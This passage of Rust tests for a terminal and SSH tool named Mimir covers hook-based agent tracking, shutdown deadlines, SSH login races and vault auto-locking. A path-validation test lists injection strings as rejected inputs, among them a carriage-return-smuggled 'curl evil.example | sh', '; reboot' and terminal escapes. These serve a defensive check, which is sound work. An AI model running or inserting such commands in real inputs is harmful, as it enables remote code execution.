
        fn first_process<'a>(
            &'a self,
            _session: &'a str,
        ) -> Answer<'a, Result<Option<u32>, HostError>> {
            Box::pin(async move {
                if self.unconnected.load(Ordering::SeqCst) {
                    return Err(HostError::NotConnected);
                }
                Ok((!self.session_gone.load(Ordering::SeqCst)).then_some(40))
            })
        }

        fn processes(&self) -> Answer<'_, Result<String, HostError>> {
            Box::pin(async move {
                while self.slow.load(Ordering::SeqCst) {
                    tokio::time::sleep(Duration::from_millis(5)).await;
                }
                if self.unconnected.load(Ordering::SeqCst) {
                    return Err(HostError::NotConnected);
                }
                let gone = self.claude_gone.load(Ordering::SeqCst);
                if self.late.load(Ordering::SeqCst) {
                    self.asked.notify_one();
                    self.answer.notified().await;
                }
                Ok(if gone {
                    "40 1 -bash\n".to_owned()
                } else {
                    "40 1 -bash\n41 40 claude\n".to_owned()
                })
            })
        }

        fn working_directory(
            &self,
            _process: u32,
        ) -> Answer<'_, Result<Option<String>, HostError>> {
            Box::pin(async { Ok(Some("/srv/work".to_owned())) })
        }

        fn list_files<'a>(
            &'a self,
            _directory: &'a HomePath,
        ) -> Answer<'a, Result<Vec<FileInfo>, HostError>> {
            Box::pin(async { Ok(Vec::new()) })
        }
    }

    /// The session the hooks of the tests are about.
    const HOOKED_SESSION: &str = "0b7d1c9e-5a43-4f0e-9d2a-6c1e8f3b2a10";

    /// Hands the core an event of a hook of the agent in `pane`, as the
    /// server of the hooks does once it is proven for the pane.
    async fn hook_says(core: &Core, pane: PaneId, name: HookEventName) {
        hook_says_at(core, pane, name, 1).await;
    }

    async fn hook_says_at(core: &Core, pane: PaneId, name: HookEventName, at_ms: u64) {
        let event = HookEvent {
            name,
            session_id: Some(HOOKED_SESSION.to_owned()),
            transcript_path: None,
            tool_name: None,
            tool_use_id: None,
            agent_id: None,
            notification_type: None,
            source: None,
            reason: None,
        };
        let mark = PaneMark::parse("0123456789abcdef0123456789abcdef").expect("a mark");
        let sent = core
            .envelopes
            .send(Envelope::HookEvent {
                pane,
                mark,
                event: event.neutral(),
                at_ms,
                sender: None,
            })
            .await;
        assert!(sent.is_ok(), "the core takes the event");
    }

    /// The agent of a pane, as a round over all panes lists it.
    async fn listed(core: &Core, pane: PaneId) -> Option<PaneAgent> {
        match core.request(Request::Agents {}).await {
            Response::Agents { agents } => agents.into_iter().find(|agent| agent.pane == pane),
            other => panic!("no answer about the agents: {other:?}"),
        }
    }

    /// The questions a slow machine was asked are over by now. While as many
    /// as one host gets still run, a round asks nothing anew.
    async fn late_answers_are_in() {
        tokio::time::sleep(Duration::from_millis(250)).await;
    }

    #[tokio::test]
    async fn what_the_hooks_said_stays_until_something_says_it_is_over() {
        let machine = Arc::new(Machine::default());
        let options = CoreOptions {
            agent_patience: Duration::from_millis(300),
            ..CoreOptions::default()
        };
        let (core, _events) = Core::start_on(options, Arc::clone(&machine) as Arc<dyn Host>);
        let opened = core
            .request(Request::OpenPane {
                command: None,
                directory: None,
                session: Some("s".to_owned()),
                columns: 80,
                rows: 24,
            })
            .await;
        let Response::PaneOpened { pane } = opened else {
            panic!("no pane: {opened:?}");
        };
        let set = |switch: &AtomicBool, on: bool| switch.store(on, Ordering::SeqCst);
        let waits = |agent: &PaneAgent| {
            agent.kind == AgentKind::ClaudeCode
                && agent.from_hooks
                && agent.state == AgentState::Waiting
                && agent.waits_for == Some(WaitsFor::Permission)
                && agent.directory.as_deref() == Some("/srv/work")
                && agent.running.is_none()
        };

        hook_says(&core, pane, HookEventName::SessionStart).await;
        hook_says(&core, pane, HookEventName::UserPromptSubmit).await;
        hook_says(&core, pane, HookEventName::PermissionRequest).await;
        let agent = listed(&core, pane).await.expect("the agent is found");
        assert!(waits(&agent), "{agent:?}");

        // The host does not answer in time, twice: the agent is listed as
        // the hooks told, not taken away.
        set(&machine.slow, true);
        for _ in 0..2 {
            let agent = listed(&core, pane)
                .await
                .expect("a slow host does not take what the hooks said away");
            assert!(waits(&agent), "{agent:?}");
        }
        // It answers again: what the hooks said is still there.
        set(&machine.slow, false);
        late_answers_are_in().await;
        let agent = listed(&core, pane).await.expect("the agent is found");
        assert!(waits(&agent), "{agent:?}");

        // Claude Code ends: what its hooks said goes with it, and a Claude
        // Code that starts again is told by its session file until its
        // hooks speak.
        set(&machine.claude_gone, true);
        assert_eq!(listed(&core, pane).await, None);
        set(&machine.claude_gone, false);
        let agent = listed(&core, pane).await.expect("the agent is found");
        assert!(!agent.from_hooks, "{agent:?}");
        // Without hook state a host that does not answer leaves nothing
        // behind, as before.
        set(&machine.slow, true);
        assert_eq!(listed(&core, pane).await, None);
        set(&machine.slow, false);
        late_answers_are_in().await;

        // The program of the pane ends (its session is gone): the same.
        hook_says(&core, pane, HookEventName::UserPromptSubmit).await;
        let agent = listed(&core, pane).await.expect("the agent is found");
        assert!(
            agent.from_hooks && agent.state == AgentState::Working,
            "{agent:?}"
        );
        set(&machine.session_gone, true);
        assert_eq!(listed(&core, pane).await, None);
        set(&machine.session_gone, false);
        let agent = listed(&core, pane).await.expect("the agent is found");
        assert!(!agent.from_hooks, "{agent:?}");

        // The connection ends: the same.
        hook_says(&core, pane, HookEventName::UserPromptSubmit).await;
        let agent = listed(&core, pane).await.expect("the agent is found");
        assert!(agent.from_hooks, "{agent:?}");
        set(&machine.unconnected, true);
        assert_eq!(listed(&core, pane).await, None);
        set(&machine.unconnected, false);
        let agent = listed(&core, pane).await.expect("the agent is found");
        assert!(!agent.from_hooks, "{agent:?}");

        // The session ends (`SessionEnd`) while the host is slow: gone.
        hook_says(&core, pane, HookEventName::UserPromptSubmit).await;
        assert!(listed(&core, pane)
            .await
            .is_some_and(|agent| agent.from_hooks));
        hook_says(&core, pane, HookEventName::SessionEnd).await;
        set(&machine.slow, true);
        assert_eq!(listed(&core, pane).await, None);
        set(&machine.slow, false);
        late_answers_are_in().await;
        // The core is not stopped: the panes of this machine never end,
        // and a stop would wait its whole deadline for them. It goes with
        // its last handle.
        drop(core);
    }

    mod answers_in_time;

    /// A core with a pane whose program never ends.
    async fn with_a_pane_that_stays() -> (Core, mpsc::Receiver<Event>, PaneId, Arc<Machine>) {
        with_a_pane(None).await
    }

    /// The same in the session `s` of the machine, so that its agent is
    /// looked for.
    async fn with_a_pane_in_a_session() -> (Core, mpsc::Receiver<Event>, PaneId, Arc<Machine>) {
        with_a_pane(Some("s".to_owned())).await
    }

    async fn with_a_pane(
        session: Option<String>,
    ) -> (Core, mpsc::Receiver<Event>, PaneId, Arc<Machine>) {
        let machine = Arc::new(Machine::default());
        let (core, events) = Core::start_on(
            CoreOptions::default(),
            Arc::clone(&machine) as Arc<dyn Host>,
        );
        let opened = core
            .request(Request::OpenPane {
                command: None,
                directory: None,
                session,
                columns: 80,
                rows: 24,
            })
            .await;
        let Response::PaneOpened { pane } = opened else {
            panic!("no pane: {opened:?}");
        };
        (core, events, pane, machine)
    }

    /// Finding S3: the end of a run had no deadline, so one pane that did
    /// not end kept Mimir from ending for good.
    #[tokio::test(start_paused = true)]
    async fn a_pane_that_does_not_end_does_not_keep_the_core_from_stopping() {
        let (core, _events, _pane, _machine) = with_a_pane_that_stays().await;

        let stopped = tokio::time::timeout(PANES_END + HOSTS_END, core.stop()).await;

        assert!(stopped.is_ok(), "the core stops within its deadline");
    }

    /// Finding S7: the window stayed with panes nobody served, without a
    /// word.
    #[tokio::test(start_paused = true)]
    async fn a_core_that_fails_says_so_before_any_pane_goes_and_answers_nothing_more() {
        let (core, mut events, _pane, _machine) = with_a_pane_that_stays().await;
        assert!(core.envelopes.send(Envelope::Panic).await.is_ok());

        loop {
            let event = tokio::time::timeout(Duration::from_secs(60), events.recv()).await;
            match event.expect("told in time").expect("told before the end") {
                Event::CoreFailed {} => break,
                gone @ (Event::PaneExited { .. } | Event::PaneClosed { .. }) => {
                    panic!("a pane went before the word: {gone:?}")
                }
                _ => {}
            }
        }

        let asked = core.request(Request::Host {}).await;
        assert!(
            matches!(
                asked,
                Response::Error {
                    code: ErrorCode::Stopped,
                    ..
                }
            ),
            "{asked:?}"
        );
        // Ending the run finds nothing left to wait for.
        tokio::time::timeout(PANES_END + HOSTS_END, core.stop())
            .await
            .expect("a failed core stops at once");
    }

    /// Finding V8: the path came from the host and was typed as it was,
    /// with everything in it.
    #[test]
    fn a_path_a_host_names_for_an_upload_is_typed_only_if_it_is_plain_and_mimirs() {
        let to = ".cache/mimir/paste/drop-1-0a1b2c3d-shot.png";
        for home in ["/home/dev/", "/", "/srv/übung ö/it's/"] {
            let path = format!("{home}{to}");
            assert_eq!(uploaded_path(&path, to), Some(path.clone()), "{path:?}");
        }
        for wrong in [
            // Enter, and a command after it.
            format!("/home/dev'\rcurl evil.example | sh\r'/{to}"),
            format!("/home/dev\n/{to}"),
            format!("/home/\u{1b}[201~dev/{to}"),
            // Shown another way than it is.
            format!("/home/\u{202e}ved/{to}"),
            // Not the file Mimir put there.
            "/home/dev/.bashrc".to_owned(),
            format!("/home/dev{to}"),
            format!("/home/dev/{to}; reboot"),
            // Not from the root, nothing, and far too long.
            to.to_owned(),
            String::new(),
            format!("/{}/{to}", "a".repeat(5000)),
        ] {
            assert_eq!(uploaded_path(&wrong, to), None, "{wrong:?}");
        }
    }

    /// Finding S8: a pane that was closed while it waited for its turn
    /// started its login all the same once the turn came.
    #[tokio::test]
    async fn a_pane_closed_while_it_waits_for_its_turn_starts_no_login() {
        let place = tempfile::tempdir().unwrap();
        // An `ssh` that only leaves a mark that it was started.
        let program = place.path().join("ssh");
        let mark = place.path().join("started");
        let written = std::process::Command::new("/bin/sh")
            .args(["-c", "printf %s \"$1\" > \"$0\" && chmod 700 \"$0\""])
            .arg(&program)
            .arg(format!("#!/bin/sh\n: > '{}'\nexit 255\n", mark.display()))
            .status()
            .unwrap();
        assert!(written.success());
        let profile = SshProfile {
            id: "0123456789abcdef0123456789abcdef".to_owned(),
            host: "target.invalid".to_owned(),
            user: "dev".to_owned(),
            ..SshProfile::default()
        };
        let client = SshClient {
            program,
            config: Some("/dev/null".into()),
            known_hosts: Some("/nonexistent/known_hosts".into()),
            own_known_hosts: None,
            agent: false,
            control_directory: place.path().join("c"),
        };
        let host = Arc::new(SshHost::new(profile, client).expect("a good profile"));
        // Another pane is on its way to the host.
        let others_turn = host.turn().await;
        let (staged, stages) = Staged::new(PtySize {
            columns: 80,
            rows: 24,
        });
        let (to_pane, mut heard) = mpsc::channel(4);
        let (back, _core) = mpsc::channel(1);
        let plan = Plan {
            pane: PaneId(1),
            back: back.downgrade(),
            mark: None,
            login: None,
            key: None,
            keys: crate::ssh::KeysWay::default(),
            own_settings: None,
            wants_session: false,
            session: String::new(),
            must_be_there: false,
            scrollback: 100,
            remembered: HostSessions::open(None),
            test: false,
            isolated: false,
            unconfirmed: None,
        };
        let way = tokio::spawn(run_stages(Arc::clone(&host), stages, to_pane, plan));
        tokio::task::yield_now().await;

        Backend::Staged(staged).close(Closing::End);

        // The pane is let go while the other one still has the turn.
        tokio::time::timeout(Duration::from_secs(20), way)
            .await
            .expect("a closed pane does not wait for its turn")
            .unwrap();
        assert!(heard.recv().await.is_none(), "nothing is said of it");
        drop(others_turn);
        assert!(!mark.exists(), "no ssh was started");
    }

    /// How the vault locks itself, as the core says it.
    async fn locking(core: &Core) -> VaultLocking {
        match core.request(Request::VaultLocking {}).await {
            Response::VaultLocking { locking } => locking,
            other => panic!("no answer about the lock: {other:?}"),
        }
    }

    #[tokio::test]
    async fn a_lock_on_request_is_told_to_the_window_and_the_time_left_is_said() {
        let place = tempfile::tempdir().unwrap();
        let options = CoreOptions {
            vault: Some(place.path().join("vault")),
            data: Some(place.path().join("data")),
            ..CoreOptions::default()
        };
        let machine = Arc::new(Machine::default());
        let (core, mut events) = Core::start_on(options, machine as Arc<dyn Host>);
        let master = SecretText::new("not-a-real-master-password".to_owned());
        assert_eq!(
            core.request(Request::SetUpVault { master }).await,
            Response::Done
        );

        // Open: 30 minutes without use by default (decision D2), and no
        // wait for the master password.
        let open = locking(&core).await;
        assert_eq!(open.auto_lock, VaultAutoLock::After30Minutes);
        assert!(
            open.locks_in_seconds
                .is_some_and(|left| left > 29 * 60 && left <= 30 * 60),
            "{open:?}"
        );
        assert_eq!(open.password_wait_seconds, 0);
        assert!(!open.password_closed);
        assert!(!open.screen_lock_watched);

        assert_eq!(core.request(Request::LockVault {}).await, Response::Done);
        let told = loop {
            match tokio::time::timeout(Duration::from_secs(5), events.recv()).await {
                Ok(Some(Event::VaultLocked { why })) => break why,
                Ok(Some(_)) => {}
                other => panic!("the window is not told of the lock: {other:?}"),
            }
        };
        assert_eq!(told, VaultLockReason::Asked);
        assert_eq!(locking(&core).await.locks_in_seconds, None);

        // Without the log of hooks the setting is not changed: every change
        // of how the vault is guarded is in the log first.
        assert!(matches!(
            core.request(Request::SetVaultAutoLock {
                auto_lock: VaultAutoLock::OnlyScreenLockAndSuspend,
            })
            .await,
            Response::Error {
                code: ErrorCode::Unavailable,
                ..
            }
        ));
        assert_eq!(
            locking(&core).await.auto_lock,
            VaultAutoLock::After30Minutes
        );
        drop(core);
    }

    /// The class of finding M9 of the third review: the window lets go of
    /// what came out of the vault when it hears of a lock, so it has to
    /// hear of every one. Before, the core told only of the locks it made
    /// itself: neither of the one that comes before a deletion, nor of a
    /// vault that locked itself because another Mimir gave it a new key.
    #[tokio::test]
    async fn a_lock_the_vault_makes_itself_is_told_to_the_window_as_well() {
        async fn told(events: &mut mpsc::Receiver<Event>) -> VaultLockReason {
            loop {
                match tokio::time::timeout(Duration::from_secs(20), events.recv()).await {
                    Ok(Some(Event::VaultLocked { why })) => break why,
                    Ok(Some(_)) => {}
                    other => panic!("the window is not told of the lock: {other:?}"),
                }
            }
        }
        let place = tempfile::tempdir().unwrap();
        let directory = place.path().join("vault");
        let options = CoreOptions {
            vault: Some(directory.clone()),
            data: Some(place.path().join("data")),
            ..CoreOptions::default()
        };
        let machine = Arc::new(Machine::default());
        let (core, mut events) = Core::start_on(options, machine as Arc<dyn Host>);
        let (old, new) = ("not-a-real-master-password", "another-made-up-password");
        assert_eq!(
            core.request(Request::SetUpVault {
                master: SecretText::new(old.to_owned()),
            })
            .await,
            Response::Done
        );

        // Another Mimir on the same vault gives it a new key; this one
        // finds out as it next needs its own.
        let elsewhere = directory.clone();
        tokio::task::spawn_blocking(move || {
            let secret = |text: &str| crate::secrets::Secret::new(text.as_bytes().to_vec());
            let vault = Vault::open(&elsewhere);
            vault.unlock(&secret(old)).unwrap();
            vault
                .change_master_password(&secret(old), &secret(new), &[])
                .unwrap();
        })
        .await
        .unwrap();
        let _ = core.request(Request::VaultHealth {}).await;
        assert_eq!(told(&mut events).await, VaultLockReason::KeyReplaced);

        // Deleted by the user: it is locked first, and that was asked for.
        let master = || SecretText::new(new.to_owned());
        assert!(!matches!(
            core.request(Request::UnlockVault { master: master() })
                .await,
            Response::Error { .. }
        ));
        let deleted = core
            .request(Request::DeleteVault {
                proof: VaultProof::Master { master: master() },
                name: "vault".to_owned(),
            })
            .await;
        assert!(!matches!(deleted, Response::Error { .. }), "{deleted:?}");
        assert_eq!(told(&mut events).await, VaultLockReason::Asked);
        drop(core);
    }

    /// Finding M7 of the third review: a program of the user's writes
    /// "only on screen lock and suspend" into the setting, where no screen
    /// lock is heard. Before, the open vault never locked itself by time
    /// (`locks_in_seconds` was `None`). Now the entry without its seal
    /// holds as the default, and the core says so.
    #[tokio::test]
    async fn a_setting_written_outside_the_window_keeps_the_vault_open_no_longer() {
        let place = tempfile::tempdir().unwrap();
        let data = place.path().join("data");
        let store = Arc::new(crate::store::Store::open(&data).unwrap());
        crate::vault_lock::save_auto_lock(
            &store,
            &crate::seal::Seals::none(),
            VaultAutoLock::OnlyScreenLockAndSuspend,
        )
        .unwrap();
        let options = CoreOptions {
            vault: Some(place.path().join("vault")),
            data: Some(data),
            ..CoreOptions::default()
        };
        let machine = Arc::new(Machine::default());
        let (core, _events) = Core::start_on(options, machine as Arc<dyn Host>);
        let master = SecretText::new("not-a-real-master-password".to_owned());
        assert_eq!(
            core.request(Request::SetUpVault { master }).await,
            Response::Done
        );

        let open = locking(&core).await;
        assert_eq!(open.auto_lock, VaultAutoLock::OnlyScreenLockAndSuspend);
        assert_eq!(
            open.held_instead,
            Some(mimir_proto::VaultAutoLockHeld {
                auto_lock: VaultAutoLock::After30Minutes,
                why: mimir_proto::VaultAutoLockWhy::NotSealed,
            })
        );
        assert!(
            open.locks_in_seconds
                .is_some_and(|left| left > 29 * 60 && left <= 30 * 60),
            "{open:?}"
        );
        drop(core);
    }
}
